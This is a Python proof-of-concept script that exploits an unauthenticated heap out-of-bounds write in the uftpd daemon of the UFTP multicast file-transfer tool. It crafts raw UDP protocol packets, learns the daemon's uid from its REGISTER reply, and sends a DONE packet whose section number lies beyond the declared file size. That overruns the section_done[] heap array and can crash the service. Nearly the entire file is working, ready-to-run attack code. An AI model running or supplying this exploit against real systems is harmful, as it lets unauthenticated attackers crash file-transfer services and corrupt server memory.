#!/usr/bin/env python3
"""uftp uftpd: unauthenticated heap out-of-bounds write leading to denial of service.

A DONE packet carries a 16-bit section number.  uftpd stores it in nak_section_last,
client_loop walks from nak_section_first up to that bound, and get_naks() uses each value
as an index into section_done[] and naklist[].  Both arrays are sized from the file size
declared in FILEINFO and the index is never checked, so a section past the declared count
writes past section_done[] on the heap.
"""

import argparse
import socket
import struct
import sys

GROUP_ID = 0x11223344
SRC_ID = 0x55667788

ANNOUNCE_HLEN = 6      # announce_h is 16 bytes, plus two IPv4 multicast addresses


def _header(func, seq=0):
    return struct.pack("!BBHIIBBBB", 0x40, func, seq, SRC_ID, GROUP_ID, 0, 9, 9, 0)


def _announce(block_size):
    # the address list stays empty, so addrlen == 0 and the daemon skips the
    # "is this announcement for me" check
    body = struct.pack("!BBBBBBHII", 1, ANNOUNCE_HLEN, 0, 3, 0, 0, block_size, 0, 0)
    body += socket.inet_aton("230.4.4.1") + socket.inet_aton("230.5.5.9")
    return _header(1, 1) + body


def _regconf(uid):
    return _header(4, 2) + struct.pack("!BBH", 4, 1, 0) + uid


def _fileinfo(size, uid, name=b"x.bin"):
    namelen = (len(name) + 3) // 4
    hlen = (28 + namelen * 4) // 4
    body = struct.pack("!BBHBBHBBHIIII", 7, hlen, 1, 0, 0, 0, namelen, 0,
                       size >> 32, size & 0xFFFFFFFF, 0, 0, 0)
    return _header(7, 3) + body + name.ljust(namelen * 4, b"\0") + uid


def _fileseg(payload):
    return _header(9, 1) + struct.pack("!BBHHH", 9, 2, 1, 0, 0) + payload


def _done(section, uid):
    return _header(10, 2) + struct.pack("!BBHHH", 10, 2, 1, section, 0) + uid


def say(line):
    print(line)
    sys.stdout.flush()


def daemon_uid(sock, host, port, block_size):
    """The daemon matches client id lists against its own uid, not our address."""
    sock.sendto(_announce(block_size), (host, port))
    for _ in range(4):
        try:
            data, _ = sock.recvfrom(2048)
        except socket.timeout:
            continue
        if len(data) >= 16 and data[1] == 2:      # REGISTER
            return data[4:8]
    return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("port", type=int, nargs="?", default=1044)
    ap.add_argument("--section", type=int, default=4096)
    ap.add_argument("--blocksize", type=int, default=1024)
    args = ap.parse_args()

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(1.0)

    uid = daemon_uid(sock, args.host, args.port, args.blocksize)
    if uid is None:
        say("[-] no REGISTER reply; the daemon is not reachable")
        return
    say("[*] daemon uid from REGISTER: %s" % uid.hex())

    sock.sendto(_announce(args.blocksize), (args.host, args.port))
    sock.sendto(_regconf(uid), (args.host, args.port))
    sock.sendto(_fileinfo(args.blocksize * 2, uid), (args.host, args.port))
    sock.sendto(_fileseg(b"A" * args.blocksize), (args.host, args.port))

    say("[*] 2048 bytes declared, 1 section; sending DONE with section=%d"
        % args.section)
    sock.sendto(_done(args.section, uid), (args.host, args.port))
    sock.close()

    say("[*] section_done[%d] = 1 was written past the allocation"
        % args.section)


if __name__ == "__main__":
    main()
